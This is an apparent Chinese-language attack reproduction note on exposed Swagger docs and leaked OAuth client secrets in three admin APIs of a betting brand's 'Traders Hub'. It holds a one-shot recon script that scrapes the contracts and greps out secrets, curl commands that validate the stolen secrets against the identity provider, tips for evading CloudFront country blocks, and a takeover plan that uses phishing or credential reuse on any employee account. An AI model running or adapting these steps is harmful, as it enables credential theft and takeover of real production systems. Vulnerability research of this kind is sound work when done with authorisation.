# Traders Hub 管理面 API — Swagger 未鉴权 + swagger/index.js OAuth 客户端 secret 泄露（复现笔记）

## 结论

三个内部管理面服务（同一套 ASP.NET Core / Kestrel + Swashbuckle + CloudFront 前置）把文档端点留在公网且不鉴权：

| 主机 | swagger.json | 内容 |
|---|---|---|
| `tradershubadmin.<brand>.com` | 200 / 93033B | `Traders Hub Admin API` v1.0.0.20，**64 条路径**：`/api/tenants/list`、`/api/tenants/sqlconnection/createPing`、租户 SQL/Redis/RabbitMQ/Elasticsearch 连接管理、管理员日志、活动会话、`/api/clients/delete` |
| `tradershubmonitoring.<brand>.com` | 200 / 162272B | `Traders Hub Monitoring API` v1.0.0.26，**13 条路径**：`/api/MonitoringRules/CreateRule\|UpdateRule\|DeleteRule`、`/api/BetSlip/GetFilteredBetSlips` |
| `tradershubsignalr.<brand>.com` | swagger.json 未取（index.js 3312B 可读） | `Traders Hub SignalR API`：30 条路径（29 条匿名 401）—— `/api/Users/GetAllUsers`、`/api/Users/GetAllConnectedUsers`、`/api/BetSlip/GetBetSlips`、BetSlip 审批/拒绝/协商、Player 创建/删除、批量导入、在线交易员与日志 |

三者 `/swagger/index.js`（Swashbuckle UI 的配置脚本）**明文输出 OAuth2 机密客户端**：

```js
// admin
var oauthConfigObject = JSON.parse('{"clientId":"traders_hub_premierbet_admin_api",
  "clientSecret":"<REDACTED>","appName":"...Swagger - Production Environment", ...}');
```

```js
// monitoring
clientId: traders_hub_production_monitoring / clientSecret: <REDACTED>
```

```js
// signalr —— 3312B 的 index.js，PKCE 授权码模式
oauthConfigObject = JSON.parse('{"clientId":"traders_hub_premierbet_signalr",
  "clientSecret":"<REDACTED>",
  "appName":"Traders Hub SignalR API Swagger - PremierBet Production Environment",
  "scopeSeparator":" ","scopes":[],
  "useBasicAuthenticationWithAccessCodeGrant":false,
  "usePkceWithAuthorizationCodeGrant":true}')
```

**数据面是安全的**：三个服务的 `/api/*` 匿名请求一律 `401 + WWW-Authenticate: Bearer`（signalr 的 30 条路径里 29 条如此）。
所以本条的真实价值是
(a) 三张完整的管理接口地图，
(b) 三枚经实测有效的机密客户端身份（client authentication 已通过），
(c) 三个客户端与其 swagger 回调均已在 IdP 注册 —— 拿到任意员工/交易员账号即可换 `traders_hub_api_scope` token。

## 前置条件

- 零 Cookie / 零 Authorization / 零 X-API-Key。
- 链路 CloudFront → Kestrel；**CloudFront 有国家封锁**，命中时返回 **403 + 986B country block 页**，换出口 IP 重试，别当成"已修复"。
- 本机有系统代理时必须 `--noproxy '*'`；证书异常加 `-k`。
- 子域命名可枚举：`tradershub` + `admin` / `monitoring` / `signalr` / `api` / `staging`，也可以从主域的 crt.sh / dnsx 结果里捞 `*hub*`。
- signalr 用 PKCE（`usePkceWithAuthorizationCodeGrant=true`），验活阶段用无效 code 即可，不必真的构造 code_verifier。

## 一键侦察脚本

```bash
#!/usr/bin/env bash
# 用法: ./traders_hub_recon.sh tradershubadmin.<brand>.com tradershubmonitoring.<brand>.com tradershubsignalr.<brand>.com
set -u
C=(curl -sk --noproxy '*' -m 30 -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0.0.0 Safari/537.36")
D=./th_out; mkdir -p "$D"

# ---------- 1. swagger 契约 ----------
for h in "$@"; do
  echo "=== $h ==="
  "${C[@]}" -D "$D/$h.hdr" -o "$D/$h.json" \
    -w "swagger.json : HTTP %{http_code} %{content_type} %{size_download}B\n" \
    "https://$h/swagger/v1/swagger.json"
  grep -iE '^(server|via|content-length|content-type):' "$D/$h.hdr"
  "${C[@]}" -o "$D/$h.index.js" -w "swagger/index.js: HTTP %{http_code} %{size_download}B\n" \
    "https://$h/swagger/index.js"
  "${C[@]}" -o /dev/null -w "swagger UI    : HTTP %{http_code} %{size_download}B\n" \
    "https://$h/swagger/index.html"
done

# ---------- 2. 解析契约 + 提凭据 ----------
python3 - "$D" <<'PY'
import json,sys,glob,os
d=sys.argv[1]
for f in glob.glob(os.path.join(d,"*.json")):
    try: j=json.load(open(f))
    except Exception: continue
    info=j.get("info",{}); p=j.get("paths",{})
    print(f"\n[{os.path.basename(f)}] {info.get('title')} v{info.get('version')} paths={len(p)}")
    print("  securitySchemes:", list((j.get("components") or {}).get("securitySchemes",{}) or {}))
    for path,v in p.items():
        for m,op in v.items():
            if m in ("get","post","put","delete","patch"):
                print(f"  {m.upper():6} {path}  [{op.get('operationId','-')}]")
PY
echo "--- 凭据 ---"
grep -hEo '"clientId"[^,}]*|"clientSecret"[^,}]*|oauthConfigObject[^;]*' "$D"/*.index.js 2>/dev/null | sort -u

# ---------- 3. 阴性对照：数据面是否真的被 Bearer 挡住 ----------
echo "=== negative controls (expect 401 + WWW-Authenticate: Bearer) ==="
"${C[@]}" -o /dev/null -D - -w 'tenants/list : %{http_code}\n' \
  "https://$(echo "$@" | awk '{print $1}')/api/tenants/list" | grep -iE 'HTTP/|www-authenticate|^$'
"${C[@]}" -o /dev/null -w 'random path  : %{http_code} %{size_download}B (expect 404)\n' \
  "https://$(echo "$@" | awk '{print $1}')/zzq-random-9f3a"
```

## 凭据验活（本条最关键的复用点）

机密客户端只要有 client_id + client_secret，就能用 `authorization_code` 授权类型做**无受害者**的客户端认证判定：
故意提交一个非法 `code`。

```bash
IDP=https://login.<brand>.com
CLIENT=traders_hub_premierbet_admin_api
SECRET=<REDACTED>          # 从 swagger/index.js 取到的最新值
REDIR=https://tradershubadmin.<brand>.com/swagger/oauth2-redirect.html

# A) 正确 secret：客户端认证通过，只剩 code 无效
curl -sk --noproxy '*' -X POST "$IDP/connect/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode grant_type=authorization_code \
  --data-urlencode client_id=$CLIENT \
  --data-urlencode client_secret=$SECRET \
  --data-urlencode code=invalidcode123 \
  --data-urlencode redirect_uri=$REDIR \
  --data-urlencode scope=traders_hub_api_scope \
  -w '\nHTTP %{http_code}\n'
# => HTTP 400 {"error":"invalid_grant"}        <-- 客户端认证成功

# B) 对照：错误 secret
#    ... client_secret=00000000-0000-0000-0000-000000000001 ...
# => HTTP 400 {"error":"invalid_client"}        <-- 修掉 secret 这一项立刻变 invalid_client

# C) 对照：不存在的 client_id → 同样 invalid_client（说明 invalid_grant 不是通用回包）
```

signalr 那一枚按同样方式验活（PKCE 客户端在假 code 阶段不做 code_verifier 校验）：

```bash
IDP=https://login.<brand>.com
CLIENT=traders_hub_premierbet_signalr
SECRET=<REDACTED>
REDIR=https://tradershubsignalr.<brand>.com/swagger/oauth2-redirect.html

curl -sk --noproxy '*' -X POST "$IDP/connect/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode grant_type=authorization_code \
  --data-urlencode client_id=$CLIENT \
  --data-urlencode client_secret=$SECRET \
  --data-urlencode code=invalidcode123 \
  --data-urlencode redirect_uri=$REDIR
# => 400 {"error":"invalid_grant"}   （正确 secret）
# 换成 00000000-0000-0000-0000-000000000001 => 400 {"error":"invalid_client"}

# 授权类型可用性对照：界定影响上限（不能无用户直接换 token）
curl -sk --noproxy '*' -X POST "$IDP/connect/token" \
  -d "grant_type=client_credentials&client_id=$CLIENT&client_secret=$SECRET&scope=traders_hub_api_scope"
# => 400 {"error":"unauthorized_client"}   （password / device_code 同）
```

**判据矩阵**

| 返回 | 含义 |
|---|---|
| `400 invalid_grant` | client_id/secret **有效**，客户端认证通过，仅 code 无效 ⇒ 凭据可用 |
| `400 invalid_client` | 客户端认证失败：secret 错 / client_id 不存在 / 该 client 不是 confidential |
| `400 unauthorized_client` | 客户端认证通过但该 grant_type 未启用（client_credentials/password/device_code） |
| `400 invalid_request` / `unsupported_grant_type` | 端点存在但参数契约不同（先看 discovery：`/connect/.well-known/openid-configuration`） |
| 302 到登录页（`/connect/authorize`） | 客户端与 redirect_uri **均已注册** ⇒ 只差一个真实员工登录即可拿到 code |

```bash
# D) 注册关系确认（不要在浏览器里真登录）。PKCE 客户端需带 code_challenge。
curl -sk --noproxy '*' -o /dev/null -D - -w 'HTTP %{http_code}\n' \
  "https://login.<brand>.com/connect/authorize?client_id=traders_hub_premierbet_signalr&response_type=code&redirect_uri=https%3A%2F%2Ftradershubsignalr.<brand>.com%2Fswagger%2Foauth2-redirect.html&scope=traders_hub_api_scope&state=abc&code_challenge=abcabcabcabcabcabcabcabcabcabcabcabcabcabc0&code_challenge_method=S256"
# => HTTP/2 302  Location: https://login.<brand>.com/Account/Login?ReturnUrl=%2Fconnect%2Fauthorize%2Fcallback%3Fclient_id%3Dtraders_hub_premierbet_signalr...
```

## 拿到契约 + scope 之后的价值路径

1. `jq -r '.paths|keys[]' admin.json | grep -Ei 'tenant|sql|redis|rabbit|elastic|session|log|client'`
   —— 租户级连接串管理接口意味着**写入即可让服务端去连任意 DB/MQ**，是后续 server-side request validation/横向的天然入口。
2. `components.schemas` 反推请求体必填字段（`TenantId`/`ConnectionString`/`Host`/`Port`），按控制器成组做访问控制验证。
3. signalr 面：`/api/BetSlip/*` 的审批/拒绝/协商、`/api/Player/*` 的创建/删除、批量导入、在线交易员与日志读取 —— token 一旦到手就是交易运营面的完整接管。
4. 只差"任意员工账号"：授权码流程里 `redirect_uri` 是自家 swagger 回调，任何能登录的员工（甚至低权限客服账号）授权一次，`traders_hub_api_scope` 就落到管理 API。钓鱼/口令复用/前端登录页凭据复用验证都只需一个普通账号。
5. 同一品牌下**不同栈的子域要分开打**：本例 `.NET/Kestrel + Swashbuckle`（`/swagger/v1/swagger.json`）与 `users-api`/`sports-api`/`gaming-api`（`Spring Boot + springdoc`，`/na/v3/api-docs`）是两套服务，字典路径完全不同。

## 失败 / 误判常见原因

- **403 + 986B**：CloudFront 国家封锁页（不是鉴权）。换出口 IP 重试，别写进结论。
- **200 但是 HTML 或极短 JSON**：系统代理/CDN 污染，加 `--noproxy '*'`，必要时 `--resolve <host>:443:<origin IP>` 钉源站。
- **swagger.json 404**：RoutePrefix 可能被改（`/swagger/v2/swagger.json`、`/api-docs`、`/openapi.json`）；先试 `/swagger/index.html` 看 UI 壳里的 `url:` 字段。signalr 主机实测只确认了 index.js，json 路径需按此思路复核。
- **只拿到 UI 静态页**：`/swagger/index.html` 是壳，契约必须单独请求 json 才算拿到；同理 `index.js` 是**另一个独立文件**，别以为抓了 json 就同时拿到 secret。
- **`invalid_client` 但 secret 看着像对的**：secret 可能已轮换（如只在 staging 有效），或该 client 在 IdP 上被登记为 public client（不允许 client_secret 认证）。从 `swagger/index.js` 重新取一次，并分别测 staging/production 两个 host。
- **回包是 `invalid_request`**：IdentityServer 版本差异，`scope` 名可能不是 `traders_hub_api_scope`；从 swagger json 的 `components.securitySchemes` 与 `/connect/.well-known/openid-configuration` 复核。
- **PKCE 客户端报 invalid_grant 属正常预期**：假 code 阶段 PKCE 不参与校验，别误以为 code_challenge 格式错了。
- 别把 401 当"漏洞不存在"：文档面/凭据泄露与数据面鉴权是两件事，报告要把两者分开写清。